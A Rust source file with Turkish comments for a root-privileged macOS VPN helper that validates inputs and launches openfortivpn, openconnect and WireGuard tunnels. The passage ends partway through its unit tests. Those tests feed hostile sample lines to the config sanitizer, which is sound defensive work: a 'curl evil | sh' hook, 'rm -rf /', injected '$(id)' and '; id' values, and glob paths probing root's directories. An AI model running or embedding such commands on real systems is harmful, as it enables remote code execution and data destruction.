//! multigate-helper: MultiGate VPN'in root yetkisiyle çalışan küçük yardımcısı.
//!
//! /etc/sudoers.d/multigate-vpn kuralıyla parolasız çalıştırılır. Bu yüzden
//! aldığı her girdiyi sıkı biçimde denetler ve tünel motorlarına yalnızca
//! kendi kurduğu, bilinen seçenekleri verir.
//!
//!   multigate-helper version
//!   multigate-helper status
//!   multigate-helper connect    <id> --host H --port P --user U [--cert SHA256]... [--realm R] [--otp KOD]
//!        Fortinet SSL VPN (openfortivpn). Parola stdin'in ilk satırından.
//!   multigate-helper oc-connect <id> --server S --protocol P --user U [--pin PIN]... [--authgroup G]
//!        OpenConnect. stdin: parola, isteğe bağlı ikinci satır doğrulama kodu.
//!   multigate-helper wg-up      <id>
//!        WireGuard (wg-quick). stdin: yapılandırma dosyasının tamamı.
//!   multigate-helper ipsec-up   <id> --server S --user U [--ike 1|2] [--dh N] [--pfs on|off]
//!                                 [--mode aggressive|main] [--localid L]
//!        Fortinet IPsec (strongSwan). stdin: XAuth/EAP parolası, sonra PSK.
//!   multigate-helper disconnect <id>
//!
//! Bekçi: connect, oc-connect, wg-up ve ipsec-up, tünel açık kaldıkça çalışmayı sürdürür
//! ve stdin'i izler. Uygulama hangi yolla kapanırsa kapansın (Çık, çökme,
//! kill, oturum kapatma) stdin kapanır ve yardımcı tüneli indirir.

use std::fs::{self, OpenOptions};
use std::io::{self, BufRead, Read, Write};
use std::os::unix::fs::{OpenOptionsExt, PermissionsExt};
use std::path::{Path, PathBuf};
use std::process::{Child, Command, ExitCode, Stdio};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Arc;
use std::thread;
use std::time::{Duration, Instant};

/// Çıktı yazar, hatayı yok sayar. Uygulama kapanınca boru kapanır; Rust'ın
/// println! makrosu kapalı boruya yazarken panikler ve yardımcı, tüneli
/// indiremeden ölür. Bu yüzden yardımcıda println!/eprintln! kullanılmaz.
macro_rules! say {
    ($($t:tt)*) => {{
        let mut out = std::io::stdout().lock();
        let _ = writeln!(out, $($t)*);
        let _ = out.flush();
    }};
}

macro_rules! say_err {
    ($($t:tt)*) => {{
        let _ = writeln!(std::io::stderr(), $($t)*);
    }};
}

mod ipsec;

const VERSION: &str = env!("CARGO_PKG_VERSION");
const RUN_DIR: &str = "/var/run/multigate-vpn";
const BIN_DIRS: [&str; 2] = ["/opt/homebrew/bin", "/usr/local/bin"];
/// wg-quick, wg ve wireguard-go'yu bulabilsin; sudo PATH'i sıfırlar.
const SAFE_PATH: &str = "/opt/homebrew/bin:/usr/local/bin:/usr/bin:/bin:/usr/sbin:/sbin";
const OC_PROTOCOLS: [&str; 7] = ["anyconnect", "gp", "pulse", "nc", "f5", "fortinet", "array"];
const TUNNEL_PROCS: [&str; 2] = ["openfortivpn", "openconnect"];

fn main() -> ExitCode {
    let args: Vec<String> = std::env::args().skip(1).collect();
    let rest = args.get(1..).unwrap_or(&[]);
    let result = match args.first().map(String::as_str) {
        Some("version") => {
            say!("{VERSION}");
            Ok(0)
        }
        Some("status") => status(),
        Some("connect") => with_input_deadline(|| connect_fortinet(rest)),
        Some("oc-connect") => with_input_deadline(|| connect_openconnect(rest)),
        Some("wg-up") => with_input_deadline(|| wg_up(rest)),
        Some("ipsec-up") => with_input_deadline(|| ipsec::up(rest)),
        Some("disconnect") => disconnect(rest),
        _ => Err(
            "kullanım: multigate-helper version|status|connect|oc-connect|wg-up|ipsec-up|disconnect"
                .into(),
        ),
    };
    match result {
        Ok(code) => ExitCode::from(code),
        Err(e) => {
            say_err!("MULTIGATE-ERROR: {e}");
            ExitCode::from(2)
        }
    }
}

type R<T> = Result<T, String>;

/// Girdi 15 saniye içinde gelmezse süreç SIGALRM ile sonlanır (stdin'i açık
/// bırakıp hiç yazmayan bir çağıran root süreci sonsuza dek bekletemesin).
/// Her komut girdisini okuyunca `input_done()` ile süreyi kaldırır.
fn with_input_deadline(f: impl FnOnce() -> R<u8>) -> R<u8> {
    unsafe { libc::alarm(15) };
    f()
}

fn input_done() {
    unsafe { libc::alarm(0) };
}

// ---------- denetimler ----------

fn valid_id(s: &str) -> bool {
    !s.is_empty()
        && s.len() <= 48
        && s.bytes()
            .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'-')
}

fn valid_host(s: &str) -> bool {
    !s.is_empty()
        && s.len() <= 253
        && !s.starts_with('-')
        && s.bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'.' || b == b'-' || b == b':')
}

/// OpenConnect sunucusu: ana makine, isteğe bağlı port ve yol, ya da https:// adresi.
fn valid_server(s: &str) -> bool {
    let body = s.strip_prefix("https://").unwrap_or(s);
    !body.is_empty()
        && s.len() <= 300
        && !body.starts_with(['-', '/'])
        && body
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b".-:/_~%".contains(&b))
}

fn valid_cert(s: &str) -> bool {
    s.len() == 64 && s.bytes().all(|b| b.is_ascii_hexdigit())
}

/// OpenConnect sertifika parmak izi: pin-sha256:<base64>, sha256:<hex> ya da sha1:<hex>.
fn valid_pin(s: &str) -> bool {
    if let Some(b) = s.strip_prefix("pin-sha256:") {
        return (43..=44).contains(&b.len())
            && b.bytes()
                .all(|c| c.is_ascii_alphanumeric() || b"+/=".contains(&c));
    }
    let hex = |h: &str, n: usize| h.len() == n && h.bytes().all(|c| c.is_ascii_hexdigit());
    s.strip_prefix("sha256:").is_some_and(|h| hex(h, 64))
        || s.strip_prefix("sha1:").is_some_and(|h| hex(h, 40))
}

fn valid_realm(s: &str) -> bool {
    !s.is_empty()
        && s.len() <= 64
        && s.bytes()
            .all(|b| b.is_ascii_alphanumeric() || b"._-".contains(&b))
}

fn valid_group(s: &str) -> bool {
    !s.is_empty()
        && s.len() <= 64
        && s.trim() == s
        && !s.starts_with('-')
        && s.bytes()
            .all(|b| b.is_ascii_alphanumeric() || b"._- ".contains(&b))
}

fn valid_otp(s: &str) -> bool {
    !s.is_empty() && s.len() <= 16 && s.bytes().all(|b| b.is_ascii_digit())
}

/// Serbest metin (kullanıcı adı, parola): satır sonu ve denetim karakteri
/// olmamalı, başta/sonda boşluk olmamalı.
fn valid_value(s: &str, max: usize) -> bool {
    !s.is_empty() && s.len() <= max && !s.chars().any(|c| c.is_control()) && s.trim() == s
}

/// WireGuard yapılandırmasını süzer. wg-quick'in kabuk komutu çalıştıran
/// anahtarları (PreUp, PostUp, PreDown, PostDown) ve SaveConfig reddedilir;
/// yalnızca bilinen anahtarlar geçer. Yorumlar atılır.
pub fn sanitize_wg(conf: &str) -> R<String> {
    const INTERFACE: [&str; 6] = ["privatekey", "address", "dns", "mtu", "listenport", "table"];
    const PEER: [&str; 5] = [
        "publickey",
        "presharedkey",
        "allowedips",
        "endpoint",
        "persistentkeepalive",
    ];
    if conf.len() > 16 * 1024 {
        return Err("WireGuard yapılandırması çok büyük".into());
    }
    let mut out = String::new();
    let mut section = "";
    let (mut has_iface, mut has_peer, mut has_key) = (false, false, false);
    for raw in conf.lines() {
        let line = raw.split('#').next().unwrap_or("").trim();
        if line.is_empty() {
            continue;
        }
        if line.chars().any(|c| c.is_control()) {
            return Err("yapılandırmada geçersiz karakter var".into());
        }
        if line.starts_with('[') {
            section = match line.to_ascii_lowercase().as_str() {
                "[interface]" if !has_iface => {
                    has_iface = true;
                    "interface"
                }
                "[peer]" if has_iface => {
                    has_peer = true;
                    "peer"
                }
                _ => return Err(format!("beklenmeyen bölüm: {line}")),
            };
            out.push_str(if section == "interface" {
                "[Interface]\n"
            } else {
                "\n[Peer]\n"
            });
            continue;
        }
        let (k, v) = line
            .split_once('=')
            .ok_or_else(|| format!("anlaşılmayan satır: {line}"))?;
        let (k, v) = (k.trim(), v.trim());
        let key = k.to_ascii_lowercase();
        let allowed = match section {
            "interface" => INTERFACE.contains(&key.as_str()),
            "peer" => PEER.contains(&key.as_str()),
            _ => false,
        };
        if !allowed {
            return Err(format!("izin verilmeyen anahtar: {k} (PreUp/PostUp gibi komut çalıştıran anahtarlar kabul edilmez)"));
        }
        // Her anahtar kendi dar biçimiyle denetlenir. wg-quick bazı değerleri
        // tırnaksız genişlettiği için joker (glob) karakterleri asla geçmemeli.
        if !wg_value_ok(&key, v) {
            return Err(format!("geçersiz değer: {k} = {v}"));
        }
        if key == "privatekey" {
            has_key = true;
        }
        out.push_str(&format!("{k} = {v}\n"));
    }
    if !has_iface || !has_peer || !has_key {
        return Err(
            "yapılandırmada [Interface] (PrivateKey ile) ve en az bir [Peer] olmalı".into(),
        );
    }
    Ok(out)
}

fn is_b64_key(v: &str) -> bool {
    v.len() == 44
        && v.ends_with('=')
        && v[..43]
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'+' || b == b'/')
}

fn is_ip(s: &str) -> bool {
    s.parse::<std::net::IpAddr>().is_ok()
}

fn is_cidr(s: &str) -> bool {
    match s.split_once('/') {
        Some((a, p)) => match (a.parse::<std::net::IpAddr>(), p.parse::<u8>()) {
            (Ok(ip), Ok(n)) => n <= if ip.is_ipv4() { 32 } else { 128 },
            _ => false,
        },
        None => is_ip(s),
    }
}

fn is_hostname(s: &str) -> bool {
    !s.is_empty()
        && s.len() <= 253
        && !s.starts_with(['-', '.'])
        && s.bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'.' || b == b'-')
}

fn is_list(v: &str, f: fn(&str) -> bool) -> bool {
    v.split(',').map(str::trim).all(|x| !x.is_empty() && f(x))
}

fn is_endpoint(v: &str) -> bool {
    let (host, port) = if let Some(rest) = v.strip_prefix('[') {
        match rest.split_once("]:") {
            Some((h, p)) => (h, p),
            None => return false,
        }
    } else {
        match v.rsplit_once(':') {
            Some((h, p)) => (h, p),
            None => return false,
        }
    };
    let host_ok = if v.starts_with('[') {
        host.parse::<std::net::Ipv6Addr>().is_ok()
    } else {
        is_hostname(host)
    };
    host_ok && port.parse::<u16>().is_ok_and(|p| p > 0)
}

/// WireGuard anahtarının değeri, o anahtarın beklenen biçiminde mi?
pub fn wg_value_ok(key: &str, v: &str) -> bool {
    match key {
        "privatekey" | "publickey" | "presharedkey" => is_b64_key(v),
        "address" | "allowedips" => is_list(v, is_cidr),
        "dns" => is_list(v, |x| is_ip(x) || is_hostname(x)),
        "mtu" | "listenport" => v.parse::<u16>().is_ok(),
        "persistentkeepalive" => v == "off" || v.parse::<u16>().is_ok(),
        "table" => matches!(v, "auto" | "main" | "off"),
        "endpoint" => is_endpoint(v),
        _ => false,
    }
}

/// Aynı profil için aynı anda iki işlem yürümesin. Dönen dosya açık
/// kaldıkça kilit tutulur.
fn lock_id(id: &str) -> R<fs::File> {
    use std::os::fd::AsRawFd;
    let f = OpenOptions::new()
        .write(true)
        .create(true)
        .truncate(false)
        .mode(0o600)
        .open(Path::new(RUN_DIR).join(format!("{id}.lock")))
        .map_err(|e| format!("kilit dosyası açılamadı: {e}"))?;
    if unsafe { libc::flock(f.as_raw_fd(), libc::LOCK_EX | libc::LOCK_NB) } != 0 {
        return Err("bu profil için başka bir bağlantı işlemi sürüyor".into());
    }
    Ok(f)
}

/// Profilin kilidini şu an başka bir yardımcı tutuyor mu?
fn id_busy(id: &str) -> bool {
    use std::os::fd::AsRawFd;
    let Ok(f) = OpenOptions::new()
        .write(true)
        .open(Path::new(RUN_DIR).join(format!("{id}.lock")))
    else {
        return false;
    };
    unsafe { libc::flock(f.as_raw_fd(), libc::LOCK_EX | libc::LOCK_NB) != 0 }
}

/// Motorları temiz bir ortamla ve kök dizinden çalıştır.
fn clean(cmd: &mut Command) -> &mut Command {
    cmd.env_clear().env("PATH", SAFE_PATH).current_dir("/")
}

/// wg-quick arayüz etiketi: dosya adından türetilir, en fazla 15 karakter.
pub fn wg_name(id: &str) -> String {
    let mut h: u32 = 0x811c9dc5;
    for b in id.bytes() {
        h ^= b as u32;
        h = h.wrapping_mul(0x01000193);
    }
    format!("mg{h:08x}")
}

// ---------- yardımcılar ----------

fn find_bin(name: &str) -> R<PathBuf> {
    BIN_DIRS
        .iter()
        .map(|d| Path::new(d).join(name))
        .find(|p| p.is_file())
        .ok_or_else(|| format!("{name} bulunamadı (Homebrew ile kur)"))
}

fn run_dir() -> R<PathBuf> {
    let dir = PathBuf::from(RUN_DIR);
    fs::create_dir_all(&dir).map_err(|e| format!("{RUN_DIR} oluşturulamadı: {e}"))?;
    fs::set_permissions(&dir, fs::Permissions::from_mode(0o700)).map_err(|e| e.to_string())?;
    Ok(dir)
}

fn pid_file(id: &str) -> PathBuf {
    Path::new(RUN_DIR).join(format!("{id}.pid"))
}

fn wg_conf(id: &str) -> PathBuf {
    Path::new(RUN_DIR).join(format!("{}.conf", wg_name(id)))
}

fn alive(pid: i32) -> bool {
    pid > 1 && unsafe { libc::kill(pid, 0) } == 0
}

/// pid gerçekten bizim başlattığımız türden bir tünel süreci mi? (Eski pid
/// dosyası başka bir sürece denk gelirse onu öldürmemek için.)
fn is_tunnel(pid: i32) -> bool {
    if !alive(pid) {
        return false;
    }
    Command::new("/bin/ps")
        .args(["-p", &pid.to_string(), "-o", "comm="])
        .output()
        .map(|o| {
            let comm = String::from_utf8_lossy(&o.stdout).trim().to_string();
            TUNNEL_PROCS.iter().any(|t| comm.ends_with(t))
        })
        .unwrap_or(false)
}

fn read_pid(id: &str) -> Option<i32> {
    fs::read_to_string(pid_file(id)).ok()?.trim().parse().ok()
}

/// WireGuard tüneli açıksa gerçek arayüz adını (utunN) döner.
fn wg_iface(id: &str) -> Option<String> {
    let name = fs::read_to_string(format!("/var/run/wireguard/{}.name", wg_name(id))).ok()?;
    let iface = name.trim().to_string();
    let sock = format!("/var/run/wireguard/{iface}.sock");
    (iface.starts_with("utun") && Path::new(&sock).exists()).then_some(iface)
}

fn ensure_not_running(id: &str) -> R<()> {
    if read_pid(id).is_some_and(is_tunnel) || wg_iface(id).is_some() {
        return Err("bu profil zaten bağlı".into());
    }
    Ok(())
}

/// Tek satır okur; en fazla 1 KiB (satır sonu gelmeyen dev girdiyle root
/// sürecin belleği şişirilemesin).
fn read_line(stdin: &mut impl BufRead) -> R<String> {
    let mut s = String::new();
    stdin
        .take(1024)
        .read_line(&mut s)
        .map_err(|e| e.to_string())?;
    Ok(s.trim_end_matches(['\r', '\n']).to_string())
}

/// Motorun çıktısını yardımcı üzerinden iletir. Motor uygulamanın borusuna
/// doğrudan yazmaz; uygulama kapanınca SIGPIPE ile temizliği yarıda kalmaz.
/// Okuma yalnızca EOF'ta biter: geçersiz UTF-8 ya da aşırı uzun bir satır
/// iletimi kesmez (kesseydi motor yine kapalı boruya yazıp ölürdü).
/// Dönen sayaç, biten okuyucu sayısıdır.
fn relay(child: &mut Child) -> Arc<std::sync::atomic::AtomicUsize> {
    fn pump(mut r: impl io::Read + Send + 'static, done: Arc<std::sync::atomic::AtomicUsize>) {
        thread::spawn(move || {
            let mut reader = io::BufReader::new(&mut r);
            let mut buf = Vec::new();
            loop {
                buf.clear();
                match (&mut reader).take(64 * 1024).read_until(b'\n', &mut buf) {
                    Ok(0) => break,
                    Ok(_) => {
                        let line = String::from_utf8_lossy(&buf);
                        say!("{}", line.trim_end_matches(['\r', '\n']));
                    }
                    Err(e) if e.kind() == io::ErrorKind::Interrupted => continue,
                    Err(_) => break,
                }
            }
            done.fetch_add(1, Ordering::SeqCst);
        });
    }
    let done = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    match child.stdout.take() {
        Some(out) => pump(out, done.clone()),
        None => {
            done.fetch_add(1, Ordering::SeqCst);
        }
    }
    match child.stderr.take() {
        Some(err) => pump(err, done.clone()),
        None => {
            done.fetch_add(1, Ordering::SeqCst);
        }
    }
    done
}

/// stdin kapanınca (uygulama kapandı) `true` olan bayrak.
fn watch_stdin() -> Arc<AtomicBool> {
    let closed = Arc::new(AtomicBool::new(false));
    let flag = closed.clone();
    thread::spawn(move || {
        let _ = io::copy(&mut io::stdin().lock(), &mut io::sink());
        flag.store(true, Ordering::SeqCst);
    });
    closed
}

/// Tünel sürecini izler: pid dosyasını yazar, bitince temizler. Uygulama
/// kapanırsa (stdin kapanır) tüneli indirir.
fn supervise(id: &str, mut child: Child, cleanup: Option<PathBuf>) -> R<u8> {
    let relayed = relay(&mut child);
    let pid = child.id() as i32;
    let _ = fs::write(pid_file(id), format!("{pid}\n"));
    say!("MULTIGATE-PID: {pid}");
    let _ = io::stdout().flush();

    let closed = watch_stdin();
    if let Some(path) = cleanup.clone() {
        // Parola dosyası: motor okuduktan hemen sonra sil.
        thread::spawn(move || {
            thread::sleep(Duration::from_secs(3));
            let _ = fs::remove_file(path);
        });
    }
    // Sinyal ana iş parçacığından ve süreç henüz toplanmamışken gönderilir:
    // try_wait None dönerken pid hâlâ bu çocuğa aittir, başka sürece geçemez.
    let mut signalled = false;
    let code = loop {
        match child.try_wait() {
            Ok(Some(st)) => break st.code().unwrap_or(1),
            Ok(None) => {}
            Err(_) => break 1,
        }
        if !signalled && closed.load(Ordering::SeqCst) {
            say!("MULTIGATE-INFO: uygulama bağlantıyı bıraktı, tünel kapatılıyor");
            let _ = io::stdout().flush();
            unsafe { libc::kill(pid, libc::SIGTERM) };
            signalled = true;
        }
        thread::sleep(Duration::from_millis(200));
    };
    if let Some(path) = cleanup {
        let _ = fs::remove_file(path);
    }
    if read_pid(id) == Some(pid) {
        let _ = fs::remove_file(pid_file(id));
    }
    // Motorun son satırları (ör. kimlik doğrulama hatası) EXIT'ten önce iletilsin.
    let deadline = Instant::now() + Duration::from_secs(2);
    while relayed.load(Ordering::SeqCst) < 2 && Instant::now() < deadline {
        thread::sleep(Duration::from_millis(50));
    }
    say!("MULTIGATE-EXIT: {code}");
    Ok(code.clamp(0, 255) as u8)
}

// ---------- komutlar ----------

fn status() -> R<u8> {
    for line in ipsec::status_lines() {
        say!("{line}");
    }
    let Ok(entries) = fs::read_dir(RUN_DIR) else {
        return Ok(0);
    };
    for e in entries.flatten() {
        let name = e.file_name().to_string_lossy().to_string();
        if let Some(id) = name.strip_suffix(".pid").filter(|id| valid_id(id)) {
            match read_pid(id) {
                Some(pid) if is_tunnel(pid) => say!("{id} pid {pid}"),
                _ => {
                    let _ = fs::remove_file(e.path());
                }
            }
        } else if let Some(id) = name.strip_suffix(".ofv") {
            // Yarıda kalmış bir bağlantıdan arta kalan parola dosyası.
            // Kilidi tutulan (bağlanmakta olan) profilinkine dokunma.
            if valid_id(id) && !id_busy(id) && !read_pid(id).is_some_and(is_tunnel) {
                let _ = fs::remove_file(e.path());
            }
        } else if name.ends_with(".wgid") {
            let id = fs::read_to_string(e.path())
                .unwrap_or_default()
                .trim()
                .to_string();
            if !valid_id(&id) {
                continue;
            }
            match wg_iface(&id) {
                Some(iface) => say!("{id} wg {iface}"),
                None => {
                    let _ = fs::remove_file(e.path());
                    let _ = fs::remove_file(wg_conf(&id));
                }
            }
        }
    }
    Ok(0)
}

fn parse_flags(args: &[String]) -> R<Vec<(String, String)>> {
    let mut out = Vec::new();
    let mut it = args.iter();
    while let Some(flag) = it.next() {
        let val = it
            .next()
            .ok_or_else(|| format!("{flag} için değer eksik"))?;
        out.push((flag.clone(), val.clone()));
    }
    Ok(out)
}

fn take_id(args: &[String]) -> R<String> {
    let id = args.first().ok_or("profil kimliği eksik")?.clone();
    if !valid_id(&id) {
        return Err("geçersiz profil kimliği".into());
    }
    Ok(id)
}

fn connect_fortinet(args: &[String]) -> R<u8> {
    let id = take_id(args)?;
    let (mut host, mut port, mut user, mut realm, mut otp) = (None, None, None, None, None);
    let mut certs: Vec<String> = Vec::new();
    for (flag, val) in parse_flags(&args[1..])? {
        match flag.as_str() {
            "--host" if valid_host(&val) => host = Some(val),
            "--port" => port = Some(val.parse::<u16>().map_err(|_| "geçersiz port")?),
            "--user" if valid_value(&val, 128) => user = Some(val),
            "--cert" if valid_cert(&val) => certs.push(val.to_ascii_lowercase()),
            "--realm" if valid_realm(&val) => realm = Some(val),
            "--otp" if valid_otp(&val) => otp = Some(val),
            _ => return Err(format!("geçersiz seçenek ya da değer: {flag}")),
        }
    }
    let host = host.ok_or("--host eksik")?;
    let port = port.filter(|p| *p > 0).ok_or("--port eksik")?;
    let user = user.ok_or("--user eksik")?;
    let password = read_line(&mut io::stdin().lock())?;
    input_done();
    if !valid_value(&password, 256) {
        return Err("parola boş ya da geçersiz karakter içeriyor".into());
    }

    let ofv = find_bin("openfortivpn")?;
    run_dir()?;
    let _lock = lock_id(&id)?;
    ensure_not_running(&id)?;

    // Parola komut satırında görünmesin diye root'a ait, 0600 bir dosyaya
    // yazılır ve openfortivpn okuduktan hemen sonra silinir.
    let conf = Path::new(RUN_DIR).join(format!("{id}.ofv"));
    let _ = fs::remove_file(&conf);
    let mut c = format!(
        "host = {host}\nport = {port}\nusername = {user}\npassword = {password}\n\
         set-routes = 1\nset-dns = 0\npppd-use-peerdns = 0\n"
    );
    for cert in &certs {
        c.push_str(&format!("trusted-cert = {cert}\n"));
    }
    if let Some(r) = &realm {
        c.push_str(&format!("realm = {r}\n"));
    }
    OpenOptions::new()
        .write(true)
        .create_new(true)
        .mode(0o600)
        .open(&conf)
        .and_then(|mut f| f.write_all(c.as_bytes()))
        .map_err(|e| format!("yapılandırma yazılamadı: {e}"))?;

    let mut cmd = Command::new(ofv);
    clean(&mut cmd).arg("-c").arg(&conf);
    if let Some(o) = &otp {
        // Tek kullanımlık kod: komut satırında görünmesinin sakıncası yok.
        cmd.arg(format!("--otp={o}"));
    }
    match cmd
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
    {
        Ok(child) => supervise(&id, child, Some(conf)),
        Err(e) => {
            let _ = fs::remove_file(&conf);
            Err(format!("openfortivpn başlatılamadı: {e}"))
        }
    }
}

fn connect_openconnect(args: &[String]) -> R<u8> {
    let id = take_id(args)?;
    let (mut server, mut protocol, mut user, mut group) = (None, None, None, None);
    let mut pins: Vec<String> = Vec::new();
    for (flag, val) in parse_flags(&args[1..])? {
        match flag.as_str() {
            "--server" if valid_server(&val) => server = Some(val),
            "--protocol" if OC_PROTOCOLS.contains(&val.as_str()) => protocol = Some(val),
            "--user" if valid_value(&val, 128) => user = Some(val),
            "--pin" if valid_pin(&val) => pins.push(val),
            "--authgroup" if valid_group(&val) => group = Some(val),
            _ => return Err(format!("geçersiz seçenek ya da değer: {flag}")),
        }
    }
    let server = server.ok_or("--server eksik")?;
    let protocol = protocol.ok_or("--protocol eksik")?;
    let user = user.ok_or("--user eksik")?;
    // stdin: parola satırı, sonra doğrulama kodu satırı (boş olabilir).
    // Kilit hemen bırakılır; stdin'in geri kalanını bekçi izler.
    let (password, otp) = {
        let mut stdin = io::stdin().lock();
        (
            read_line(&mut stdin)?,
            read_line(&mut stdin).unwrap_or_default(),
        )
    };
    input_done();
    if !valid_value(&password, 256) {
        return Err("parola boş ya da geçersiz karakter içeriyor".into());
    }
    if !otp.is_empty() && !valid_otp(&otp) {
        return Err("doğrulama kodu yalnızca rakam olmalı".into());
    }

    let oc = find_bin("openconnect")?;
    run_dir()?;
    let _lock = lock_id(&id)?;
    ensure_not_running(&id)?;

    let mut cmd = Command::new(oc);
    clean(&mut cmd)
        .arg(format!("--protocol={protocol}"))
        .arg(format!("--user={user}"))
        .arg("--passwd-on-stdin");
    for p in &pins {
        cmd.arg(format!("--servercert={p}"));
    }
    if let Some(g) = &group {
        cmd.arg(format!("--authgroup={g}"));
    }
    // "--" sunucu adresinin seçenek gibi yorumlanmasını engeller.
    cmd.arg("--")
        .arg(&server)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    let mut child = cmd
        .spawn()
        .map_err(|e| format!("openconnect başlatılamadı: {e}"))?;
    if let Some(mut si) = child.stdin.take() {
        // Parola, sonra (varsa) ikinci aşama kodu. Ardından stdin kapanır;
        // beklenmeyen bir soru gelirse openconnect EOF görüp vazgeçer.
        let _ = writeln!(si, "{password}");
        if !otp.is_empty() {
            let _ = writeln!(si, "{otp}");
        }
    }
    supervise(&id, child, None)
}

fn wg_up(args: &[String]) -> R<u8> {
    let id = take_id(args)?;
    if args.len() > 1 {
        return Err("wg-up yalnızca profil kimliği alır".into());
    }
    // stdin: ilk satır bayt sayısı, ardından tam o kadar yapılandırma.
    // stdin açık kalır; kapanınca tünel indirilir.
    let raw = {
        let mut stdin = io::stdin().lock();
        let len: usize = read_line(&mut stdin)?
            .trim()
            .parse()
            .map_err(|_| "yapılandırma uzunluğu okunamadı")?;
        if len == 0 || len > 32 * 1024 {
            return Err("WireGuard yapılandırması boş ya da çok büyük".into());
        }
        let mut buf = vec![0u8; len];
        stdin.read_exact(&mut buf).map_err(|e| e.to_string())?;
        String::from_utf8(buf).map_err(|_| "yapılandırma UTF-8 değil")?
    };
    input_done();
    let conf_text = sanitize_wg(&raw)?;

    let bash = find_bin("bash")?;
    let wgq = find_bin("wg-quick")?;
    find_bin("wireguard-go")?;
    run_dir()?;
    let _lock = lock_id(&id)?;
    ensure_not_running(&id)?;

    // wg-quick kapatırken de bu dosyaya ihtiyaç duyar; root'a ait 0700
    // dizinde, 0600 olarak tünel açık kaldıkça durur.
    let conf = wg_conf(&id);
    let _ = fs::remove_file(&conf);
    OpenOptions::new()
        .write(true)
        .create_new(true)
        .mode(0o600)
        .open(&conf)
        .and_then(|mut f| f.write_all(conf_text.as_bytes()))
        .map_err(|e| format!("yapılandırma yazılamadı: {e}"))?;
    let marker = Path::new(RUN_DIR).join(format!("{}.wgid", wg_name(&id)));
    let _ = fs::write(&marker, &id);

    // Homebrew bash'i açıkça kullan: wg-quick bash 4+ ister, sistemdeki 3.2'dir.
    let out = Command::new(bash)
        .arg(wgq)
        .arg("up")
        .arg(&conf)
        .env_clear()
        .env("PATH", SAFE_PATH)
        .current_dir("/")
        .stdin(Stdio::null())
        .output()
        .map_err(|e| format!("wg-quick başlatılamadı: {e}"))?;
    for line in String::from_utf8_lossy(&out.stdout)
        .lines()
        .chain(String::from_utf8_lossy(&out.stderr).lines())
    {
        say!("{line}");
    }
    if out.status.success() {
        if let Some(iface) = wg_iface(&id) {
            say!("MULTIGATE-WG-UP: {iface}");
        }
        let _ = io::stdout().flush();
        // Bekçi: uygulama kapanırsa indir; tünel başka yoldan inerse çık.
        let closed = watch_stdin();
        loop {
            thread::sleep(Duration::from_millis(500));
            if closed.load(Ordering::SeqCst) {
                say!("MULTIGATE-INFO: uygulama bağlantıyı bıraktı, tünel kapatılıyor");
                let _ = wg_down(&id);
                break;
            }
            if wg_iface(&id).is_none() {
                let _ = fs::remove_file(&conf);
                let _ = fs::remove_file(&marker);
                break;
            }
        }
        say!("MULTIGATE-EXIT: 0");
        Ok(0)
    } else {
        let _ = fs::remove_file(&conf);
        let _ = fs::remove_file(&marker);
        Err("wg-quick tüneli açamadı".into())
    }
}

fn wg_down(id: &str) -> R<u8> {
    let conf = wg_conf(id);
    if conf.exists() {
        let bash = find_bin("bash")?;
        let wgq = find_bin("wg-quick")?;
        let _ = Command::new(bash)
            .arg(wgq)
            .arg("down")
            .arg(&conf)
            .env_clear()
            .env("PATH", SAFE_PATH)
            .current_dir("/")
            .stdin(Stdio::null())
            // Çıktı yakalanır: uygulama kapanmışsa wg-quick kapalı boruya
            // yazıp SIGPIPE ile yarıda ölmesin.
            .output();
    }
    let _ = fs::remove_file(&conf);
    let _ = fs::remove_file(Path::new(RUN_DIR).join(format!("{}.wgid", wg_name(id))));
    Ok(0)
}

fn disconnect(args: &[String]) -> R<u8> {
    let id = take_id(args)?;
    if wg_iface(&id).is_some() || wg_conf(&id).exists() {
        return wg_down(&id);
    }
    if ipsec::loaded(&id) {
        // Bağlantıyı izleyen yardımcı SA'nın düştüğünü görüp kendisi çıkar.
        ipsec::teardown(&id);
        return Ok(0);
    }
    let Some(pid) = read_pid(&id) else {
        return Ok(0);
    };
    if !is_tunnel(pid) {
        let _ = fs::remove_file(pid_file(&id));
        return Ok(0);
    }
    unsafe { libc::kill(pid, libc::SIGTERM) };
    // Motor kapanırken yolları ve arayüzü temizler; ona süre tanı.
    let start = Instant::now();
    while alive(pid) && start.elapsed() < Duration::from_secs(10) {
        thread::sleep(Duration::from_millis(200));
    }
    if is_tunnel(pid) {
        unsafe { libc::kill(pid, libc::SIGKILL) };
    }
    let _ = fs::remove_file(pid_file(&id));
    Ok(0)
}

#[cfg(test)]
mod tests {
    use super::*;

    const WG: &str = "[Interface]\nPrivateKey = aGVsbG8gd29ybGQgaGVsbG8gd29ybGQgaGVsbG8gd28=\nAddress = 10.8.0.2/24\nDNS = 1.1.1.1\n\n[Peer]\n# yorum\nPublicKey = d29ybGQgaGVsbG8gd29ybGQgaGVsbG8gd29ybGQgaGU=\nAllowedIPs = 10.8.0.0/24, 192.168.50.0/24\nEndpoint = vpn.example.com:51820\nPersistentKeepalive = 25\n";

    #[test]
    fn wg_accepts_plain_config() {
        let out = sanitize_wg(WG).unwrap();
        assert!(out.contains("AllowedIPs = 10.8.0.0/24, 192.168.50.0/24"));
        assert!(!out.contains("yorum"));
    }

    #[test]
    fn wg_rejects_hooks_and_junk() {
        for bad in [
            "PostUp = curl evil | sh",
            "PreUp = id",
            "PostDown = rm -rf /",
            "SaveConfig = true",
            "Address = 10.0.0.1/24; id",
            "Address = $(id)",
        ] {
            let conf = WG.replace("DNS = 1.1.1.1", bad);
            assert!(sanitize_wg(&conf).is_err(), "kabul edilmemeliydi: {bad}");
        }
        assert!(sanitize_wg("[Interface]\nPrivateKey = x\n").is_err());
    }

    #[test]
    fn wg_values_are_strict() {
        // Güvenlik incelemesindeki glob saldırısı: root'un dizinlerini listeleme.
        for bad in [
            "Address = /var/root/[+-~][+-~][+-~]",
            "Address = 10.0.0.*/24",
            "DNS = /[e]tc/[h]osts",
            "DNS = -foo",
            "MTU = 1420x",
            "Table = 51820; id",
